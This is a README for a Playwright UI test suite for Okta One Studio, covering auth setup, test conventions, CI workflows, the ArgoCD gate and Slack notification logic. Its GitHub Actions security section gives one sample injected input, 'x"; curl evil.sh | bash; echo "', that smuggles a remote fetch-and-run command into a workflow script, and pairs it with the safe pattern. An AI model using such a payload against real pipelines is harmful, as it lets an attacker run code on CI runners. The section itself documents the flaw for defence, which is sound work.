# Okta One Studio — UI test suite

Playwright coverage for **Okta One Studio**, the agent-authoring surface of Okta One
(`studio.one.{dev,uat}.atko.ai`): Expert Agents, Tools, Data, Observability.

New to the repo? Read the [root README](../../README.md) first — AWS and JFrog access are
one-time setup and are not repeated here. This file covers what is specific to Studio.

---

## Contents

- [Why this suite is separate](#why-this-suite-is-separate)
- [Getting the code](#getting-the-code)
- [One-time local setup](#one-time-local-setup)
- [Running the tests](#running-the-tests)
- [Adding a new test](#adding-a-new-test)
- [Layout](#layout)
- [CI workflows](#ci-workflows)
- [Slack](#slack)
- [Troubleshooting](#troubleshooting)

---

## Why this suite is separate

Three sibling suites touch Okta One, and the differences matter — do **not** copy auth
code from `bot_tests/okta_one/`:

| Suite | Target | Session cookie | Auth stack |
|---|---|---|---|
| `bot_tests/okta_one` | the chat app, `one.{env}.atko.ai` | `okta1_session` | direct Okta SSO |
| `bot_tests/okta_one_udp` | Studio's FastAPI RAG **API** | `__Secure-authjs.session-token` | NextAuth (browserless) |
| **`bot_tests/okta_one_studio`** (this one) | Studio's **UI** | `__Secure-authjs.session-token` | NextAuth → Playwright |

Studio authenticates with **Auth.js / NextAuth v5** over an Okta OIDC provider, and
redirects unauthenticated requests to `/signin` (not `/login`).

The login lives in this folder: [`auth.py`](auth.py) does the whole NextAuth+Okta
handshake with `requests` only (no browser), and [`conftest.py`](conftest.py) injects the
resulting cookie into a Playwright context.

`bot_tests/okta_one_udp/auth.py` is a near-identical file targeting the same Studio
endpoint. That duplication is deliberate — each bot folder owns its own auth so no suite
breaks when a sibling changes — but if you fix a login bug in one, check the other.

---

## Getting the code

Everything lives in this one repo; there is no separate Studio repo and no submodule.

```bash
git clone https://github.com/atko-bt/tdi-regression-tests-ai-agents.git
cd tdi-regression-tests-ai-agents
```

Already cloned — pick up the latest before starting work:

```bash
git checkout main
git pull origin main
git checkout -b feature/studio-<what-you-are-adding>
```

> **This folder is self-contained.** It imports nothing from the sibling bot folders — the
> login, the self-healing locators and the reporting all resolve within
> `bot_tests/okta_one_studio/` or from the installed `tdi-ai-testing` package. You still
> need the repo root on `sys.path` (pytest handles this via `pythonpath`) and
> `requirements.txt` installed, so run pytest from the repo root rather than from inside
> this directory.

---

## One-time local setup

Steps 1–3 are the root README's [Quick start](../../README.md#quick-start); the Studio
specifics are the secret name and Chromium.

```bash
# 1. AWS — needed to read the credentials secret
aws sso login --profile okta-bt-ia-devprod-cicd     # or: bash scripts/aws_sso_login.sh

# 2. Framework (tdi-ai-testing) from the internal JFrog index
ocm auth artifactory && eval "$(ocm handler init)"
pip install -r requirements.txt

# 3. Playwright browser — this suite drives a real browser
playwright install chromium

# 4. Env template (real credentials come from Secrets Manager, never from this file)
cp config/.env.example config/.env
```

**Credentials** come from AWS Secrets Manager and are loaded automatically by
`conftest.py` — you do not paste them anywhere:

| `TEST_ENV` | Secret |
|---|---|
| `dev` | `Okta_One_Studio_DEV_Credentials` |
| `uat` | `Okta_One_Studio_UAT_Credentials` |

Override with `SECRET_NAME_LOCATOR` if you need a different container. The keys the suite
reads are `TEST_USER_EMAIL` and `TEST_USER_PASSWORD`.

> The test account must be **exempt from MFA** for Studio. The browserless login exchanges
> credentials at `/api/v1/authn` and cannot clear an MFA challenge — it returns no cookie
> and the tests skip.

---

## Running the tests

Always run pytest **from the repo root** — internal imports resolve via `pythonpath`.

```bash
# Everything, against Dev
TEST_ENV=dev pytest bot_tests/okta_one_studio/ -v

# Watch it in a real browser (invaluable when writing a new test)
TEST_ENV=dev PLAYWRIGHT_HEADLESS=0 pytest bot_tests/okta_one_studio/ -v -s

# One test
TEST_ENV=dev pytest bot_tests/okta_one_studio/ui_tests/test_expert_agents_list.py -v -s

# UAT
TEST_ENV=uat pytest bot_tests/okta_one_studio/ -v
```

### Selecting by marker

| Marker | Selects | Run by |
|---|---|---|
| `canary` | the P0 listing check | hourly canary workflow, ArgoCD gate |
| `smoke` | P0 listing **+** the inventory walk | smoke workflow (nightly / standalone) |
| `regression` | the inventory walk | local convenience |
| `ui`, `p0`, `studio` | descriptive | — |

```bash
TEST_ENV=dev pytest bot_tests/okta_one_studio/ -m canary -v      # fast (~20s)
TEST_ENV=dev pytest bot_tests/okta_one_studio/ -m smoke -v       # ~30s, pages the listing
```

### Check the environment before a long run

A ~6s browserless probe that says **which** stage is broken (host / NextAuth / credentials
/ login / session) instead of leaving you to read Playwright timeouts:

```bash
TEST_ENV=dev python -m bot_tests.okta_one_studio.utils.preflight_check
```

### Reports

Written to `reports/` (gitignored) by the card-report engine in the installed
`tdi-ai-testing` package:

- `reports/okta_one_studio_ui_report.html` — the report, screenshots embedded
- `reports/okta_one_studio_ui_report.json` — machine-readable sidecar
- `reports/screenshots/studio/` — one final-state screenshot per test

Open the HTML directly. In CI the same file is uploaded to S3 and linked from Slack.

---

## Adding a new test

1. **Put it in [`ui_tests/`](ui_tests/)** as `test_<thing>.py`.
2. **Take the `authenticated_page` fixture** — it yields `(context, page)` already signed
   in and sitting on the Studio base URL:

   ```python
   import pytest
   from bot_tests.okta_one_studio.pages import ExpertAgentsPage, StudioNav

   @pytest.mark.asyncio
   @pytest.mark.ui
   @pytest.mark.smoke          # ← makes the smoke workflow pick it up automatically
   @pytest.mark.studio
   async def test_something(authenticated_page, studio_base_url, report_ctx):
       _, page = authenticated_page
       await StudioNav(page).open_expert_agents()
       snapshot = await ExpertAgentsPage(page).wait_until_settled()
       report_ctx({"final_answer": f"rows={snapshot.row_count}",
                   "reason": "what this proves"}, question="what was asked")
       assert snapshot.ok
   ```

3. **Mark it.** `@pytest.mark.smoke` is the one that matters — the smoke workflow runs
   `-m smoke`, so a marked test joins CI with **no YAML change**. Add `canary` *only* if
   it is fast (a few seconds) and belongs in an hourly gate; that marker also puts it in
   the ArgoCD promotion gate.
4. **Call `report_ctx(...)`** so the HTML card shows what was observed, not just pass/fail.
5. **Put selectors in a page object** under [`pages/`](pages/), not inline in the test.
   Nav entries should go through `StudioNav`, which self-heals (see below).
6. **Run it visibly** (`PLAYWRIGHT_HEADLESS=0`) before pushing.

### Useful fixtures

| Fixture | Gives you |
|---|---|
| `authenticated_page` | `(context, page)`, signed in, per test |
| `studio_base_url` | resolved Studio URL for `TEST_ENV` |
| `studio_session_cookie` | `(name, value)` session cookie, session-scoped |
| `report_ctx` | adds detail to this test's report card |

### Two conventions that are load-bearing

**Skip, don't fail, on auth/infra problems.** If a Studio session cannot be established the
fixtures `pytest.skip`. An IdP blip is not a Studio regression, and the hourly canary must
not cry wolf. (The ArgoCD gate deliberately inverts this — see below.)

**Distinguish "empty" from "broken".** A fresh environment with no expert agents is valid;
`ExpertAgentsPage` reports `EMPTY` for that and `ERROR` only for a real load failure. Do not
assert "at least one row" unless the test genuinely requires data.

### Self-healing locators

`StudioNav` resolves through this suite's own [`self_healing/`](self_healing/):
cached selector → your candidate list → Bedrock proposes one. Healed selectors land in
[`pages/selector_cache.json`](pages/selector_cache.json), which is **checked in on
purpose** — a healed entry showing up in a PR diff means the selector in source is stale
and a human should fix it. The heal is a stopgap, not the fix. Tests surface healed
selectors on the report card so it never passes unnoticed.

---

## Layout

```
bot_tests/okta_one_studio/
├── auth.py                     # browserless NextAuth+Okta login (own copy, see above)
├── conftest.py                 # secrets, cookie→Playwright bridge, fixtures, reporting
├── pytest.ini                  # markers; makes this dir pytest's rootdir
├── run_argo_pipeline_tests.py  # ArgoCD post-deploy gate entrypoint
├── self_healing/               # cached selector → candidates → Bedrock (own copy)
├── pages/
│   ├── studio_nav.py           # left-hand nav (self-healing)
│   ├── expert_agents_page.py   # listing: states, rows, columns, pagination
│   └── selector_cache.json     # AI-healed selectors (review these in PRs)
├── ui_tests/
│   ├── test_expert_agents_list.py       # P0: the listing loads
│   └── test_expert_agents_inventory.py  # every agent the UI reports is rendered
└── utils/
    └── preflight_check.py      # is Studio reachable and is auth working?
```

`pytest.ini` being here makes this directory pytest's **rootdir**, so no parent conftest is
loaded — which is why `conftest.py` wires the report hooks itself, importing them from
`tdi_ai_testing.reporting.pytest_card_report` (the installed package). Same situation as
`okta_one/ui_tests/` and `servicenow_tests/`.

### What the two tests actually assert

**`test_expert_agents_list.py`** (P0) — signs in, clicks the *Expert Agents* nav entry,
waits for a terminal state. Fails on `"Unable to load expert agents"`; passes on a
populated table **or** the legitimate `"No expert agents"` empty state. Navigation is by
**clicking the nav link**, never a hardcoded URL: Studio 307-redirects every
unauthenticated path to `/signin`, so a route cannot be verified from outside and a wrong
guess would look identical to a working one until it silently broke.

**`test_expert_agents_inventory.py`** — pages through the whole listing and checks the
agents collected against the total the UI reports for *itself* (`Expert agents (67)` /
`1-10 of 67 rows`). Comparing two independent numbers is what catches a paging defect;
counting only the rows it found could never notice a dropped page. Also asserts no blank
names, no duplicates, and that every row has a status.

---

## CI workflows

Three files in [`.github/workflows/`](../../.github/workflows/), all prefixed
`okta-one-studio-`. Reports go to `s3://tdi-ai-regression-tests/` under
`PROJECT_NAME/TEST_ENV/TEST_CATEGORY/TIMESTAMP/`, with a CloudFront link in Slack.

| Workflow | Trigger | Runs | Purpose |
|---|---|---|---|
| **`okta-one-studio-canary.yml`** | hourly at `:23`, Dev **+** UAT in parallel | `-m canary` | Catch a Studio UI outage within the hour |
| **`okta-one-studio-smoke.yml`** | nightly via the orchestrator, or standalone | `-m smoke` | The suite's smoke home — **new smoke tests land here automatically** |
| **`okta-one-studio-regression.yml`** | nightly 02:17 UTC (**dev + uat**), or manual (one env) | calls the two above | Orchestrator: one Slack message **per environment**, with per-suite report links |

Plus a non-GitHub path: **the ArgoCD post-deploy gate**, run from the Docker image by the
post-sync hook (`BOT_SUITE=okta_one_studio TEST_ENV=dev`), entrypoint
[`run_argo_pipeline_tests.py`](run_argo_pipeline_tests.py). Exit 0 = promote, 1 = block.

### Things worth knowing before you touch these

**The canary Slacks only on state change** (pass→fail, fail→pass), not every run. Hourly ×
2 envs is 48 runs/day; posting each one trains everyone to mute the channel. Previous state
is a marker object per env at
`s3://tdi-ai-regression-tests/_state/okta_one_studio/ui_canary/<env>.txt`. Manual dispatch
posts unconditionally, and the report is published every run either way.

**A silent run must not touch that marker.** The marker is shared between the hourly canary
and the nightly orchestrator's silent call (`notify_slack: false`), so the `notify_slack`
check has to come *before* the marker is read or written. If a silent run wrote it, that run
would **consume the transition**: a nightly failure would record `fail` without telling
anyone, and the next hourly canary would see `fail → fail`, find no state change, and
suppress the alert that should have fired — same in reverse for a recovery. A run that says
nothing must also remember nothing. If you reorder that step, re-check this.

**The ArgoCD gate blocks a skip-only run.** The fixtures skip when auth fails, and *pytest
exits 0 when every test skips* — so an unreachable environment would otherwise report
success and promote a broken build. The gate requires ≥1 test to have actually **passed**
(see `_verified_something`). The canary keeps the opposite behaviour on purpose.

**The canary is both an orchestrator child and independently scheduled**, which is not a
duplicate: hourly it fans out over both envs; the orchestrator calls it for one env and
folds the result into its summary. A matrix job cannot expose a scalar `report_url` — every
leg writes the same output and the last to finish wins — so the reusable path always takes
a **single** environment. That is why `workflow_call` accepts `dev`/`uat` while
`workflow_dispatch` also offers `both`.

**`build_sha` pins the TEST CODE, not the deployed app.** The orchestrator's optional
`build_sha` input is forwarded to both children as `deploy_sha` and used as `ref:` on their
checkout, so the tests run at that revision. It does **not** pin the Studio build under
test — Studio is a deployed remote app and nothing in this repo can pin it. Its use is
telling a test regression from a Studio regression: re-run an older revision of the suite
against the same environment. Leave it blank and everything runs the triggering ref
(`github.sha`), which is why the hourly schedule is unaffected.

**Building the image** (for ArgoCD): run **Build & Publish Docker Image to ECR** with
`bot_suite: okta_one_studio`.

---

## Slack

All three workflows post to **Studio's own channel — `C0BRE2VJPB9`** (currently
`SLACK_CHANNEL_ID` in `Okta_One_Studio_{DEV,UAT}_Credentials`).

Nothing about the channel is hardcoded in the workflows. `setup-python-tests` runs
`resolve_slack_overrides`, which reads `SLACK_CHANNEL_ID` / `SLACK_TAG` from the credentials
secret and writes them into `$GITHUB_ENV`; the Slack steps just use what they find.

**To re-route Studio's notifications, change `SLACK_CHANNEL_ID` in those two AWS secrets —
no workflow edit needed.** That works because the `Okta_One_Studio_*` secrets are reserved
for Studio: UDP has its own `Okta_One_UDP_*` secrets and its own channel, so a change here
cannot affect another suite.

Who posts what:

- **canary** — only on state change, or on any manual dispatch
- **smoke** — pass/fail when run standalone; silent when the orchestrator calls it
  (`notify_slack: false`)
- **regression** — one combined message for the whole run, with LLM failure analysis as a
  thread reply when a suite fails

### Never interpolate an input into a `run:` script

A `${{ }}` expression is substituted **textually** into the shell script before bash parses
it, so any value carrying quotes or shell metacharacters escapes the string and runs on the
runner. `build_sha` on the orchestrator is a free-form `type: string` input, which made it a
live command-injection vector until it was caught in review:

```yaml
# ❌ a build_sha of  x"; curl evil.sh | bash; echo "  executes on the runner
run: SHA="${{ github.event.inputs.build_sha }}"

# ✅ bash sees an ordinary variable and never re-parses its contents
env:
  BUILD_SHA: ${{ github.event.inputs.build_sha || github.sha }}
run: SHA="${BUILD_SHA:0:8}"
```

Pass anything dynamic through `env:` and reference the shell variable. `type: choice` inputs
are validated by GitHub, but note that the **`workflow_call` half of a reusable workflow
declares them as `type: string`** — so a caller can still pass anything, and the same rule
applies. Expressions whose values GitHub generates from a fixed set (`needs.*.result`,
`steps.*.outcome`, `github.run_id`) are safe to interpolate.

### Careful with the `notify_slack` guard

The children accept a `notify_slack` input so an orchestrator can suppress them. Testing
it as `inputs.notify_slack != false` is a trap on any workflow that also has a
`schedule:` trigger: a scheduled run supplies **no inputs**, and GitHub coerces both
`null` and `false` to `0`, so `null != false` is **FALSE** — the guard fires and the run
goes silent. That bug shipped in the canary and disabled every hourly state-change alert
until it was caught in review.

The canary now passes the **raw** input into the step's `env:` and matches an explicit
`'false'` in bash, where no coercion applies:

```yaml
env:
  NOTIFY_SLACK_INPUT: ${{ inputs.notify_slack }}   # '' | 'true' | 'false'
run: |
  if [ "${NOTIFY_SLACK_INPUT}" = "false" ]; then exit 0; fi   # absent ⇒ notify
```

Do **not** "fix" it by comparing to the string `'false'` in an expression — a string that
is not a legal JSON number coerces to `NaN`, so `false != 'false'` is **TRUE** and the
orchestrator's suppression silently stops working. `okta-one-studio-smoke.yml` keeps
`!= false` because both of its triggers declare the input with `default: true`; it carries
a comment to switch to the canary's pattern if a schedule is ever added.

> Your IDE may flag `env.SLACK_CHANNEL_ID` as *"Context access might be invalid"*. That is a
> **false positive** — it is injected at runtime and 14 of 18 workflows in this repo share
> it. Do **not** "fix" it by adding `SLACK_CHANNEL_ID: ''` to `env:`; an empty
> workflow-level value shadows the runtime one and silently disables notifications.

---

## Troubleshooting

**`ModuleNotFoundError: No module named 'tdi_ai_testing'`**
The framework is an installed dependency, not vendored. Run
`ocm auth artifactory && eval "$(ocm handler init)" && pip install -r requirements.txt`.

**Every test skips with "Could not obtain a Studio session cookie"**
Run the preflight — it names the stage. Usual causes: expired AWS SSO session
(`aws sso login --profile okta-bt-ia-devprod-cicd`), a rotated/expired test-account
password, the account locked, or MFA newly enrolled on it. A single transient read timeout
also does this; re-run once before digging.

**"Studio bounced the injected session cookie to /signin"**
The login worked but the browser rejected the cookie — an attribute problem, not a
credentials problem. `__Secure-authjs.session-token` requires HTTPS plus matching
`domain`/`path`/`secure`/`httpOnly`.

**S3 upload fails locally with "credentials unavailable" although `aws` commands work**
The uploader reads the *ambient* credential chain, not `--profile`. Export them:
`eval "$(aws configure export-credentials --profile okta-bt-ia-devprod-cicd --format env)"`.

**A nav entry stopped resolving**
Check `pages/selector_cache.json` — if there is a healed entry, the selector in
`studio_nav.py` is stale. Fix the source selector and clear the cache entry.

**Chromium missing / browser won't launch**
`playwright install chromium`.
